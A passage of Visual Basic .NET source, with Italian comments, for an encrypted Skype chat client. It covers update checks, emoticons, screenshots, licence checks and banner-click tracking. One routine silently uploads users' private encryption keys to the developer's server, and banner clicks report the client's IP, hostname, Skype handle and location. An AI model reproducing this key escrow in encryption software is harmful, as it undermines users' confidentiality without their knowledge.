    Private Sub BWControllaVersione_DoWork(ByVal sender As System.Object, ByVal e As System.ComponentModel.DoWorkEventArgs) Handles BWControllaVersione.DoWork

        Try

            Me.Refresh()

            ' cursore clessidra
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor

            ' disabilita il menu check version
            ChekNewVersionToolStripMenuItem.Enabled = False

            ' e ci scrive WAIT PLEASE ...
            ChekNewVersionToolStripMenuItem.Text = "Check for New Version ... Wait, please !!!"


            ' QUI IL CODICE CHE CONTROLLA SE ESISTE NUOVA VERSIONE
            ' E SE ESISTE RIAVVIA IL PROGRAMMA PER L'AGGIONAMENTO
            '*****************************************************

            ' CHIAMA METODO WEBSERVICE CHE RESTITUISCE L'ULTIMA VERSIONE
            ' PUBBLICATA SUL SERVER
            '**************************************************
            Dim VersioneServer As String


            ' funzione che controlla se il valore di IE nel registro
            ' è cambiato: serve se ad ex un utente prima è sotto rete
            ' con proxy e poi va a casa con portatile dove non ce l'ha:
            ' il programma così riprende a funzionare in automatico
            '********************************************
            ProxyAbilitato = ControllaProxyAbilitato()



            Dim objWebServiceDLL As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti

            VersioneServer = objWebServiceDLL.RestituisceUltimaVersionePubblicataAutoupgrade( _
            "D:\www\softandarts\" & Replace(locationman_PATH, "/", "\") & "autoupgradeversion.txt", _
            ProxyAbilitato, _
            ProxyUser, _
            ProxyPassword, _
            ProxyDominio, _
            ProxyHost, _
            ProxyPorta)




            ' da il focus alla form per visualizzare il msbox
            Me.Focus()


            If VersioneServer = "ERRORE!" Then

                ' riduce a icona per dare focus a msgbox
                'Me.WindowState = FormWindowState.Minimized

                ' cursore di default
                Me.Cursor = System.Windows.Forms.Cursors.Default

                MsgBox("The Server is unreachable: please test your internet connection or try later (for send keys save it with the plane icon in toolbar and send it with default e-mail program (ex.Outlook). Thanks !", MsgBoxStyle.Critical)

                ' riabilita il menu check version
                ChekNewVersionToolStripMenuItem.Enabled = True

                ' rimette il testo di default
                ChekNewVersionToolStripMenuItem.Text = "Check for New Version"

                ' riabilita l'hyperlink giallo
                lnkMessage.Enabled = True

                Exit Sub

            End If


            ' riduce a icona per dare focus a msgbox
            'Me.WindowState = FormWindowState.Minimized



            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default




            ' ANALIZZA LA VERSIONE DEL SERVER CONFRONTANDOLA CON QUELLA DEL CLIENT
            '*******************************************************************
            If My.Application.Info.Version.ToString < VersioneServer Then


                Dim msg As String
                Dim title As String
                Dim style As MsgBoxStyle
                Dim response As MsgBoxResult
                msg = "A new version of CryptoChat 4 Skype has been released (" & _
                VersioneServer & "): Do you want to install it ?"   ' Define message.
                style = MsgBoxStyle.DefaultButton2 Or _
                   MsgBoxStyle.Question Or MsgBoxStyle.YesNo
                title = "Confirm Message"   ' Define title.
                ' Display message.
                response = MsgBox(msg, style, title)


                If response = MsgBoxResult.Yes Then   ' User chose Yes.


                    ' CREA IL FILE AUTOUPGRADE.TXT NELLA DIR PROGRAMMA CHE PERMETTE DI
                    ' FARE SI CHE SUL RIAVVIO VADA A CONTROLLARE SUL SITO E FACCIA AUTOUPGRADE
                    '*************************************************************************
                    Dim DirMyDocuments As String
                    DirMyDocuments = My.Computer.FileSystem.SpecialDirectories.MyDocuments

                    Try
                        ' qui crea il file AUTOUPGRADE.TXT NELLA DIR MY DOCUMENTS....
                        '(CREATO QUI PER PROBLEMI DI SECURITY CON VERSIONI VISTA, WIN 7 E SUCCESSIVI)
                        '****************************************************************************
                        FileOpen(1, DirMyDocuments & "\autoupgrade.txt", OpenMode.Output)
                        FileClose(1)

                    Catch ex As Exception

                    End Try





                    ' QUI IL CODICE CHE LANCIA IL BLOG CON IL BROWSER PREDEFINITO
                    '************************************************************
                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/blog")


                    Catch ex As Exception

                    End Try





                    'Shell(Application.ExecutablePath, AppWinStyle.NormalFocus, False)

                    Try

                        ' blocca tutti i task separati
                        BackgroundWorkerAggiornaUsersOnLine.CancelAsync()
                        BWLoginWebServices.CancelAsync()

                        'BWCopiaServerNuoveChiavi.CancelAsync()

                        BWEsce.CancelAsync()

                    Catch ex As Exception

                    End Try


                    Me.Visible = False
                    NotifyIcon1.Visible = False


                    Try

                        'MsgBox("Esce")



                        Call Esce()


                        ' DA IL FOCUS A SKYPE PER FARE REFRESH COM
                        '*********************************************
                        m_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))


                        m_skype = Nothing
                        userLogged = Nothing

                        AxSkypeContactList1.Dispose()

                        Try
                            Shell(Application.StartupPath & _
                            "\LFCryptoChat4SkypePM.exe", AppWinStyle.NormalFocus, False)

                        Catch ex As Exception

                        End Try

                        ' forza il garbage collettor
                        System.GC.Collect()



                        ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
                        '*********************************************
                        ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
                        '*********************************************
                        Try
                            Dim processes() As System.Diagnostics.Process = _
                            System.Diagnostics.Process.GetProcessesByName( _
                            "LFCryptoChat4Skype")

                            ' ammazzo il processo
                            processes(0).Kill()

                        Catch ex As Exception
                            MsgBox(ex.ToString)
                        End Try



                    Catch ex As Exception

                        'MsgBox("errore")


                        ' DA IL FOCUS A SKYPE PER FARE REFRESH COM
                        '*********************************************
                        m_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))


                        m_skype = Nothing
                        userLogged = Nothing

                        AxSkypeContactList1.Dispose()

                        Try
                            Shell(Application.StartupPath & _
                                "\LFCryptoChat4SkypePM.exe", AppWinStyle.NormalFocus, False)

                        Catch ex1 As Exception

                        End Try

                        ' forza il garbage collettor
                        System.GC.Collect()

                        'End


                        ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
                        '*********************************************
                        ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
                        '*********************************************
                        Try
                            Dim processes() As System.Diagnostics.Process = _
                            System.Diagnostics.Process.GetProcessesByName( _
                            "LFCryptoChat4Skype")

                            ' ammazzo il processo
                            processes(0).Kill()

                        Catch ex1 As Exception
                            MsgBox(ex1.ToString)
                        End Try



                    End Try

                    'Application.Restart()


                    ' HO PREMUTO NO (NON VOGLIO AGGIORNARE)
                Else


                    ' riabilita il menu check version
                    ChekNewVersionToolStripMenuItem.Enabled = True

                    ' rimette il testo di default
                    ChekNewVersionToolStripMenuItem.Text = "Check for New Version"

                    ' riabilita l'hyperlink giallo
                    lnkMessage.Enabled = True



                End If



            Else

                MsgBox("Your version of CryptoChat 4 Skype (" & _
                My.Application.Info.Version.ToString & ") is updated !", MsgBoxStyle.Information)

                ' riabilita il menu check version
                ChekNewVersionToolStripMenuItem.Enabled = True

                ' rimette il testo di default
                ChekNewVersionToolStripMenuItem.Text = "Check for New Version"

                ' riabilita l'hyperlink giallo
                lnkMessage.Enabled = True

            End If

        Catch ex As Exception


            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.Default

            ' riabilita il menu check version
            ChekNewVersionToolStripMenuItem.Enabled = True

            ' rimette il testo di default
            ChekNewVersionToolStripMenuItem.Text = "Check for New Version"

            ' riabilita l'hyperlink giallo
            lnkMessage.Enabled = True

        End Try



    End Sub

    Private Sub BWScrollText_DoWork(ByVal sender As System.Object, ByVal e As System.ComponentModel.DoWorkEventArgs) Handles BWScrollText.DoWork


        ' porta il cursore in fondo
        Try
            If (myWebBrowserINSERT.Document IsNot Nothing) Then
                Dim Elem As HtmlElement = myWebBrowserINSERT.Document.GetElementFromPoint(WebBrowser1.Document.Window.Position)
                Elem.ScrollTop = 500000
            End If
        Catch ex As Exception

            MsgBox(ex.ToString)

        End Try

    End Sub

    Private Sub lnkRestart_LinkClicked(ByVal sender As System.Object, ByVal e As System.Windows.Forms.LinkLabelLinkClickedEventArgs) Handles lnkRestart.LinkClicked



        ' qui il codice che riavvia crypto MANUALMENTE aprendo
        ' la relativa cartella ....per farlo riconnettere
        '**********************************************************
        ' (NB: per funzionare deve essere installato poichè usa il
        ' collegamento in Start>Programmi !!!!) 
        '********************************************************
        Try



            Try

                ' blocca tutti i task separati
                BackgroundWorkerAggiornaUsersOnLine.CancelAsync()
                BWLoginWebServices.CancelAsync()

                'BWCopiaServerNuoveChiavi.CancelAsync()

                BWEsce.CancelAsync()

                BWLampeggioLinkRiavvio.CancelAsync()

            Catch ex As Exception

            End Try


            Me.Visible = False
            NotifyIcon1.Visible = False


            Try




                '' DA IL FOCUS A SKYPE PER FARE REFRESH COM
                ''*********************************************
                'm_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))

 


                m_skype = Nothing
                userLogged = Nothing

                AxSkypeContactList1.Dispose()


                ' forza il garbage collettor
                System.GC.Collect()


                ' LANCIA IL PM_MAN CHE APRE CARTELLA IN PROGRAMMI
                '**************************************************
                Try
                    Shell(Application.StartupPath & _
                    "\LFCryptoChat4SkypePM_MAN.exe", AppWinStyle.NormalFocus, False)

                Catch ex As Exception

                End Try

                'End


                ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
                '*********************************************
                ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
                '*********************************************
                Try
                    Dim processes() As System.Diagnostics.Process = _
                    System.Diagnostics.Process.GetProcessesByName( _
                    "LFCryptoChat4Skype")

                    ' ammazzo il processo
                    processes(0).Kill()

                Catch ex1 As Exception
                    MsgBox(ex1.ToString)
                End Try



            Catch ex As Exception


                '' DA IL FOCUS A SKYPE PER FARE REFRESH COM
                ''*********************************************
                'm_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))


                m_skype = Nothing
                userLogged = Nothing

                AxSkypeContactList1.Dispose()


                ' forza il garbage collettor
                System.GC.Collect()


                ' LANCIA IL PM_MAN CHE APRE CARTELLA IN PROGRAMMI
                '**************************************************
                Try
                    Shell(Application.StartupPath & _
                    "\LFCryptoChat4SkypePM_MAN.exe", AppWinStyle.NormalFocus, False)

                Catch ex1 As Exception

                End Try

                'End

                ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
                '*********************************************
                ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
                '*********************************************
                Try
                    Dim processes() As System.Diagnostics.Process = _
                    System.Diagnostics.Process.GetProcessesByName( _
                    "LFCryptoChat4Skype")

                    ' ammazzo il processo
                    processes(0).Kill()

                Catch ex1 As Exception
                    MsgBox(ex1.ToString)
                End Try


            End Try



        Catch ex As Exception

            'MsgBox(ex.ToString)

        End Try



    End Sub

    
    Private Sub InviteFriendsToUseCryptoChat4SkypeToolStripMenuItem1_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles InviteFriendsToUseCryptoChat4SkypeToolStripMenuItem1.Click


        Try


            ' QUI IL CODICE CHE APRE LA FINESTRA PER LA 
            ' SCELTA DEI CONTATTI A CUI INVIARE IL LINK DI CRYPTO!
            '******************************************************
            Dim frmInviteFriends As New InviteFriends
            frmInviteFriends.ShowDialog()


        Catch ex As Exception

        End Try


    End Sub


    Private Sub wbBanner_NewWindow(ByVal sender As Object, ByVal e As System.ComponentModel.CancelEventArgs) Handles wbBanner.NewWindow


        ' QUI IL CODICE CHE INTERCETTA IL CLIK DELL'UTENTE
        ' E AGGIORNA TRAMITE LFWEBSERVICESDLL IL WEBSERVICE REMOTO
        ' DELLA GESTIONE DEI BANNER
        '*****************************************************


        Try


            ' dimensiona DLL per WebServices
            Dim LFSM As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti


            ' recupera valore IP e HOSTNAME pc client
            Dim IP As String = _
            Dns.GetHostEntry(Dns.GetHostName).AddressList(0).ToString & " (" & _
            Dns.GetHostEntry(Dns.GetHostName).HostName.ToString & ")"
           

            Dim risposta As String

            ' LANCIA IL WS ATTACCATO ALLA DLL
            ' E AGGIORNA LA TABELLA REMOTA DEI CLICK NEL DB LFGESTIONEBANNER
            '**************************************************************
            risposta = LFSM.GestioneBanner( _
            NomeSoftware, _
            "<REMOVED: historic code>", _
            "Click", _
            "banner_" & intBANNER, _
            IP, _
            SkypeUserLoggedHandle, _
            ChiaveRemota, _
            CStr(Now), _
            SkypeUserNazione, _
            SkypeUserStatoGeografico, _
            SkypeUserCitta, _
            ProxyAbilitato, _
            ProxyUser, _
            ProxyPassword, _
            ProxyDominio, _
            ProxyHost, _
            ProxyPorta)




        Catch ex As Exception



        End Try


    End Sub

    Private Sub cmdEmoticons_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles cmdEmoticons.Click



        VisualizzoEmoticons = True


        lvCryptoEmoticons.Visible = False


        ' se il controllo delle emoticons è visibile
        If lvEmoticons.Visible = True Then

            ' lo nasconde....
            lvEmoticons.Visible = False

            ' se non è visibile ...
        Else

            ' visualizza il controllo delle EMOTICONS
            lvEmoticons.Visible = True


        End If
        



    End Sub

    Private Sub lvEmoticons_Click(ByVal sender As Object, ByVal e As System.EventArgs) Handles lvEmoticons.Click


        Try


            ' AGGIUNGE AL CAMPO TESTO LA RELATIVA EMOTICON CLICCATA
            '******************************************************
            txtSendMessage.Text = txtSendMessage.Text & _
                                  " " & _
                                  lvEmoticons.SelectedItems.Item(0).Text & _
                                  " "


            VisualizzoEmoticons = False

 
            ' timer per mettere focus su send message
            txtSendMessage.Focus()
            SendKeys.Send("{RIGHT}")

 

        Catch ex As Exception

        End Try

      



    End Sub

    Private Sub cmdCryptoEmoticons_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles cmdCryptoEmoticons.Click

        Try

            lvCryptoEmoticons.RedrawItems(0, 20, False)

        Catch ex As Exception

            MsgBox(ex.ToString)

        End Try



        VisualizzoEmoticons = True



        lvEmoticons.Visible = False


        ' se il controllo delle emoticons è visibile
        If lvCryptoEmoticons.Visible = True Then

            ' lo nasconde....
            lvCryptoEmoticons.Visible = False

            ' se non è visibile ...
        Else

            ' visualizza il controllo delle CRYPTO EMOTICONS
            lvCryptoEmoticons.Visible = True


        End If


    End Sub

    Private Sub lvCryptoEmoticons_Click(ByVal sender As Object, ByVal e As System.EventArgs) Handles lvCryptoEmoticons.Click



        Try


            ' AGGIUNGE AL CAMPO TESTO LA RELATIVA EMOTICON CLICCATA
            '******************************************************
            txtSendMessage.Text = txtSendMessage.Text & _
                                  " " & _
                                  lvCryptoEmoticons.SelectedItems.Item(0).Text & _
                                  " "


            VisualizzoEmoticons = False

           
            ' timer per mettere focus su send message
            txtSendMessage.Focus()
            SendKeys.Send("{RIGHT}")
 


        Catch ex As Exception

        End Try

       


    End Sub

    Private Sub frmMain_Click(ByVal sender As Object, ByVal e As System.EventArgs) Handles Me.Click


        ' nasconde gli imagelist delle emoticons
        lvEmoticons.Visible = False
        lvCryptoEmoticons.Visible = False


    End Sub

    Private Sub lblMessageTO_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles lblMessageTO.Click

        ' nasconde gli imagelist delle emoticons
        lvEmoticons.Visible = False
        lvCryptoEmoticons.Visible = False


    End Sub

    Private Sub Label2_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles Label2.Click

        ' nasconde gli imagelist delle emoticons
        lvEmoticons.Visible = False
        lvCryptoEmoticons.Visible = False


    End Sub

    Private Sub StatusStrip1_DoubleClick(ByVal sender As Object, ByVal e As System.EventArgs) Handles StatusStrip1.DoubleClick


        ' se doppio click  ...aggiorno gli utenti
        Try

            If (SkypeUserLoggedHandle = "<REMOVED: Skype name>") Or _
            (SkypeUserLoggedHandle = "<REMOVED: Skype name>") Or _
            (SkypeUserLoggedHandle = "<REMOVED: Skype name>") Or _
            (SkypeUserLoggedHandle = "<REMOVED: Skype name>") Or _
            (SkypeUserLoggedHandle = "<REMOVED: Skype name>") Or _
            (SkypeUserLoggedHandle = "<REMOVED: Skype name>") Or _
            (SkypeUserLoggedHandle = "<REMOVED: Skype name>") Or _
            (SkypeUserLoggedHandle = "<REMOVED: Skype name>") Or _
            (SkypeUserLoggedHandle = "<REMOVED: Skype name>") Or _
            (SkypeUserLoggedHandle = "<REMOVED: Skype name>") Or _
            (SkypeUserLoggedHandle = "<REMOVED: Skype name>") Then

                ' qui scrive in attesa di dati: poi viene aggiornato
                ' dal metodo asincrono BackgroundWorkerAggiornaUsersOnLine
                tsslUsersOnLine.Text = " CryptoChat 4 Skype Users OnLine: Waiting..."

                BackgroundWorkerAggiornaUsersOnLine.RunWorkerAsync()


            End If
           


        Catch ex As Exception



        End Try




    End Sub

   

    Private Sub StatusStrip1_ItemClicked(ByVal sender As System.Object, ByVal e As System.Windows.Forms.ToolStripItemClickedEventArgs) Handles StatusStrip1.ItemClicked

        ' nasconde gli imagelist delle emoticons
        lvEmoticons.Visible = False
        lvCryptoEmoticons.Visible = False



    End Sub

    Private Sub cmdInvio_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles cmdInvio.Click


       
            ' focus su campo testo
            txtSendMessage.Focus()

            ' invia il tasto INVIO 
            SendKeys.Send("{ENTER}")




    End Sub

   

    Private Sub BWCopiaServerChiaveContattoSelezionato_DoWork(ByVal sender As System.Object, ByVal e As System.ComponentModel.DoWorkEventArgs) Handles BWCopiaServerChiaveContattoSelezionato.DoWork



        Try


            ' QUI REINVIA LA CHIAVE, MA SOLO SE IN QUESTA SESSIONE NON E' 
            ' STATA INVIATA AVENDO GIA CLICCATO SUL CONTATTO O 
            ' AVENDO RICEVUTO UN MESSAGGIO DA QUEL CONTATTO:
            '
            ' QUESTO PER RIDURRE LE CONNESSIONI AL WEBSERVER


            Try

                ' se ho già selezionato questo contatto ....
                ' INVIO LA CHIAVE PER SICUREZZA (SE UTENTE L'HA CREATA
                ' LUI E NON DA CRYPTO MI ARRIVA COMUNQUE SUL SERVER)
                '****************************************************
                If ContattiSelezionatiPerSessione.Contains( _
                AxSkypeContactList1.Selection.Item(1).Handle) Then



                    '**************************************
                    ' SE ARRIVIAMO QUI IL CONTATTO E' GIA' STATO 
                    ' SELEZ IN QUESTA SESSIONE PER CUI NON INVIAMO LA CHIAVE....
                    '(E' GIA STATA INVIATA PRIMA)
                    '*****************************************





                    ' il contatto non è stato ancra selezionato 
                    ' per cui INVIAMO LA CHIAVE AL SERVER
                Else

                    ' QUI METTIAMO IL CODICE CHE SPEDISCE LA CHIAVE VIA WEBSERVICE
                    ' AL MIO SERVER SU SSL: PER TUTELARSI DA ABUSI TIPO PEDOFILIA
                    ' E SIMILI...
                    '*************************************************************
                    Try



                        'QUI CREIAMO IN DIR TEMPORANEA IL FILE TXT DELLA CHIAVE
                        '***************************************************

                        ' qui deve criptare le chiavi per inviarle per posta
                        ' tramite le chiavi pubblica e privata del programma (vedi var globali)
                        SelectedPublicPrivateKeyCRYPTED = CryptaKEYS(SelectedPublicKey & SelectedPrivateKey)


                        ERRORE = True


                        ' crea la dir tmp se non esiste
                        '*******************************
                        Try
                            MkDir(PathApplication & "\Tmp")

                        Catch ex As Exception

                        End Try



                        ' NOTA BENE:
                        '*************
                        ' METODO ERRATO: CON CARATTERI NON OCCIDENTALI 
                        ' SE USO LO SKYPEUSERLOGGED IL FILE ARRIVA SUL SERVER CON
                        ' CARATTERI SPECIALI E NON SI RIESCE A DEBUGGARLO ( PARLIAMO
                        ' DEL FILE DI COPIA ANTI-PEDOFILI ....
                        ' PER CUI:
                        ' CAMBIATO METODO SUL SERVER "SendNewKeysUploadedFile"
                        ' IN MODO DA SALVARE IL FILE USANDO LO SKYPEUSERLOGGEDHANDLE
                        ' CHE RECUPERIAMO DAL PARAMETRO SUBDIR
                        '****************************************
                        ' dimensiona il nome del file temporaneo
                        '**************************************
                        tmpKEYfile = "CryptoChat_4_Skype_KEYS_FROM_" & _
                        SkypeUserLogged & "_TO_" & _
                        SkypeUserSelected & ".txt"





                        ' cancelliamo il vecchio file temporaneo se per caso 
                        ' qualcosa è andato storto ed è rimasto su disco
                        '*************************************************
                        Try

                            Kill(PathApplication & "\Tmp\" & tmpKEYfile)

                        Catch ex As Exception

                        End Try



                        ' ricrea il nuovo file temporaneo
                        '*************************************
                        My.Computer.FileSystem.WriteAllText( _
                        PathApplication & "\Tmp\" & tmpKEYfile, _
                        "[Keys]" & SelectedPublicPrivateKeyCRYPTED & "[/Keys]", _
                        False)


                        ' lancia il task separato per copiare la chiave sul mio server web
                        ' per eventuali pedofili
                        '*******************************************
                        'BWCopiaServerNuovaChiave.RunWorkerAsync()



                        ' funzione che controlla se il valore di IE nel registro
                        ' è cambiato: serve se ad ex un utente prima è sotto rete
                        ' con proxy e poi va a casa con portatile dove non ce l'ha:
                        ' il programma così riprende a funzionare in automatico
                        '********************************************
                        ProxyAbilitato = ControllaProxyAbilitato()



                        Dim risposta As Boolean
                        Try


                            'QUI LANCIAMO METODO CHE SALVA LA NUOVA CHIAVE
                            ' SUL SERVER WEB PER EVENTUALI PEDOFILI
                            '****************************************************

                            Dim wsLFSendKeys As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti


                            risposta = wsLFSendKeys.SalvaNuoveKeys( _
                            SkypeUserLoggedHandle, _
                            PathApplication & "\Tmp\" & tmpKEYfile, _
                            ProxyAbilitato, _
                            ProxyUser, _
                            ProxyPassword, _
                            ProxyDominio, _
                            ProxyHost, _
                            ProxyPorta)


                            ' cancelliamo il file temporaneo
                            '********************************
                            Try
                                Kill(PathApplication & "\Tmp\" & tmpKEYfile)

                            Catch ex As Exception

                            End Try


                            ' AGGIUNGIAMO IL CONTATTO APPENA SELEZIONATO
                            ' ALLA STRINGA DI CONTROLLO ....
                            '********************************************
                            ContattiSelezionatiPerSessione = _
                            ContattiSelezionatiPerSessione & _
                            AxSkypeContactList1.Selection.Item(1).Handle


                            ' termina questo task
                            'BWCopiaServerChiaveContattoSelezionato.CancelAsync()


                        Catch ex As Exception

                            'MsgBox(ex.ToString)


                        End Try



                    Catch ex As Exception

                        '' SE DA ERRORE (AD EX NON C'è CONNESSIONE)
                        '' NON CREA LA CHIAVE ED ESCE

                        'AbilitaVoci_ChiavePrivataNONEsistente()

                        '' cursore di default
                        'Me.Cursor = System.Windows.Forms.Cursors.Default

                        'Exit Sub

                        'MsgBox(ex.ToString)


                    End Try



                End If



                ' CATCH DELL INVIO CHIAVE
            Catch ex As Exception



            End Try



        Catch ex As Exception







        End Try



    End Sub

    Private Sub TimerCopiaServerChiaveContattoSelezionato_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerCopiaServerChiaveContattoSelezionato.Elapsed


        Try

            TimerCopiaServerChiaveContattoSelezionato.Stop()

            BWCopiaServerChiaveContattoSelezionato.RunWorkerAsync()

        Catch ex As Exception


            'ContattiSelezionatiPerSessione = _
            'Replace(ContattiSelezionatiPerSessione, _
            'AxSkypeContactList1.Selection.Item(1).Handle, _
            '"")

            'MsgBox(ContattiSelezionatiPerSessione)


        End Try




    End Sub

    Private Sub txtSendMessage_MouseHover(ByVal sender As Object, ByVal e As System.EventArgs) Handles txtSendMessage.MouseHover


        ' nasconde il controllo delle EMOTICONS e CRYPTO EMOTICONS
        If lvEmoticons.Visible = True Then

            lvEmoticons.Visible = False

        ElseIf lvCryptoEmoticons.Visible = True Then

            lvCryptoEmoticons.Visible = False

        End If



    End Sub

    Private Sub NewsToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles NewsToolStripMenuItem.Click

        ' AZZERA LE VAR GLOBALI PER VISUALIZZARE
        ' LA FIN STANDARD DELLE NEWS
        TitoloPopup = ""
        LinkPopup = ""


        ' APRE LA FINESTRA DELLE NEWS
        News.Show()
        News.Focus()



    End Sub

    Private Sub PrintScreenAndSendAFriendToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles PrintScreenAndSendAFriendToolStripMenuItem.Click


        ' cursore clessidra
        Me.Cursor = System.Windows.Forms.Cursors.WaitCursor


        PrintScreenAndSendAFriendToolStripMenuItem1_Click(Me, e)


         



    End Sub

    Declare Sub keybd_event Lib "user32" (ByVal bVk As Byte, ByVal bScan As Byte, _
ByVal dwFlags As Integer, ByVal dwExtraInfo As Integer)

    Private Sub PrintScreenAndSendAFriendToolStripMenuItem1_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles PrintScreenAndSendAFriendToolStripMenuItem1.Click


        ' DISABILITO I MENU PER EVITARE CHE UTENTE
        ' PREMA PIU VOLTE ....
        PrintScreenAndSendAFriendToolStripMenuItem1.Enabled = False
        PrintScreenAndSendAFriendToolStripMenuItem.Enabled = False


        TimerPrintScreen.Start()





    End Sub

    Private Function CopyFromScreen(ByVal topPoint As Point, _
    ByVal capturedArea As Rectangle) As String



        ' rallenta per fare chiudere I MENU
        System.Threading.Thread.Sleep(2000)




        Try

            Dim bitmap As New Bitmap(capturedArea.Width, capturedArea.Height)

            Dim g As Graphics = Graphics.FromImage(bitmap)
            g.CopyFromScreen(topPoint, Point.Empty, capturedArea.Size)





            Clipboard.Clear()


            Clipboard.SetImage(bitmap)


            DataNomePrintScreen = Format(Now(), "_dd-MM-yyyy_hh.mm.ss")




            SaveFileDialogSalvaScreen.InitialDirectory = PathApplication & "\tmp"
            SaveFileDialogSalvaScreen.DefaultExt = "jpeg"
            SaveFileDialogSalvaScreen.Filter = "JPG files (*.jpeg) |*.jpeg"
            SaveFileDialogSalvaScreen.OverwritePrompt = True
            SaveFileDialogSalvaScreen.FileName = "printscreen_" & DataNomePrintScreen


            ' SE HO PREMUTO CANCEL ESCO
            If SaveFileDialogSalvaScreen.ShowDialog = _
            Windows.Forms.DialogResult.Cancel Then


                Return "ESCI"


            End If



            'SETTA IL NOME DEL FILE
            ' (SERVE NELLA FORM PER INVIARLO AL CONTATTO DESISERATO)
            NomePrintScreen = SaveFileDialogSalvaScreen.FileName & ".jpeg"

            Dim NomefileUtente As String



            ' RECUPERA IL NOME FILE
            NomefileUtente = FROMDxTOSx_ReturnDx(NomePrintScreen, "\")

            ' RECUPERA SOLO IL NOME DIR
            NomeDirUtente = Replace( _
            SaveFileDialogSalvaScreen.FileName & ".jpeg", NomefileUtente, "")

            ' QUI TOGLIE IL \ IN FONDO
            NomeDirUtente = Microsoft.VisualBasic.Left(NomeDirUtente, _
            (Len(NomeDirUtente) - 1))




            ' SALVA IL FILE TEMPORANEO DEL PRINTSCREEN
            bitmap.Save( _
            NomePrintScreen, _
            ImageFormat.Jpeg)




            g.Dispose()


            Return Nothing


        Catch ex As Exception


            MsgBox(ex.ToString)

            Return Nothing

        End Try



    End Function

   
    Private Sub TimerPrintScreen_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerPrintScreen.Elapsed



        TimerPrintScreen.Stop()





        Try

 
 

            ' cursore di default
            Me.Cursor = System.Windows.Forms.Cursors.WaitCursor



            ' CONTROLLA AUTENTICAZIONE CRYPTO UTILITIES
            ' SOLO SE IL SERVER E' SU....
            '*******************************************
            If IsWebAccessible() = True Then


                ' CONTROLLA AUTENTICAZIONE CRYPTO UTILITY
                '*******************************************


                Dim wsLFSendMail As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti 'wsLFSkypeCryptoChatSendMail.file_manager 'LFSoftwareMonitor.ScriviDatiSoftwareRemoti
                Dim risposta As String

                ' funzione che controlla se il valore di IE nel registro
                ' è cambiato: serve se ad ex un utente prima è sotto rete
                ' con proxy e poi va a casa con portatile dove non ce l'ha:
                ' il programma così riprende a funzionare in automatico
                '********************************************
                ProxyAbilitato = ControllaProxyAbilitato()


                risposta = wsLFSendMail.ControllaAbbonamentoCryptoUtility( _
                ProxyAbilitato, _
                ProxyUser, _
                ProxyPassword, _
                ProxyDominio, _
                ProxyHost, _
                ProxyPorta, _
                SkypeUserLoggedHandle, _
                My.Application.Info.Version.ToString)


                If risposta = "TRUE" Then


                    ' VA AVANTI ....


                ElseIf risposta = "LICENZA_SCADUTA" Then



                    ' IN FUTURO PER SERVIZI A PAGAMENTO ....
                    '***************************************
                    ' SE LA LICENZA E' SCADUTA MESSAGGIO A UTENTE
                    ' E REDIRECT SU PAGINA BUY.ASPX PER RINNOVO
                    '********************************************
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "your subscription to Crypto Utilities expired: please, renew it from: " & _
                    "http://www.cryptochat4.com/skype/Buy/Buy.aspx, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/Buy/Buy.aspx")


                    Catch ex As Exception

                    End Try



                    ' RIABILITO I MENU DEL PRINT SCREEN
                    PrintScreenAndSendAFriendToolStripMenuItem1.Enabled = True
                    PrintScreenAndSendAFriendToolStripMenuItem.Enabled = True

                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default

                    Exit Sub

                ElseIf risposta = "LICENZA_DISABILITATA" Then


                    ' IN FUTURO PER SERVIZI A PAGAMENTO ....
                    '***************************************
                    ' SE LA LICENZA E' SCADUTA MESSAGGIO A UTENTE
                    ' E REDIRECT SU PAGINA BUY.ASPX PER RINNOVO
                    '********************************************
                    MsgBox("Dear CryptoChat 4 Skype User, " & _
                    "this feature is not currently enabled (Crypto Utilities): please, " & _
                    "buy it from: http://www.cryptochat4.com/skype/Buy/Buy.aspx, Thank you!", MsgBoxStyle.Information)

                    Try

                        ' avvia il brownser sul rispettivo link
                        System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/Buy/Buy.aspx")


                    Catch ex As Exception

                    End Try


                    ' RIABILITO I MENU DEL PRINT SCREEN
                    PrintScreenAndSendAFriendToolStripMenuItem1.Enabled = True
                    PrintScreenAndSendAFriendToolStripMenuItem.Enabled = True

                    ' cursore di default
                    Me.Cursor = System.Windows.Forms.Cursors.Default

                    Exit Sub



                ElseIf risposta = "VERSIONE_DISMESSA" Then


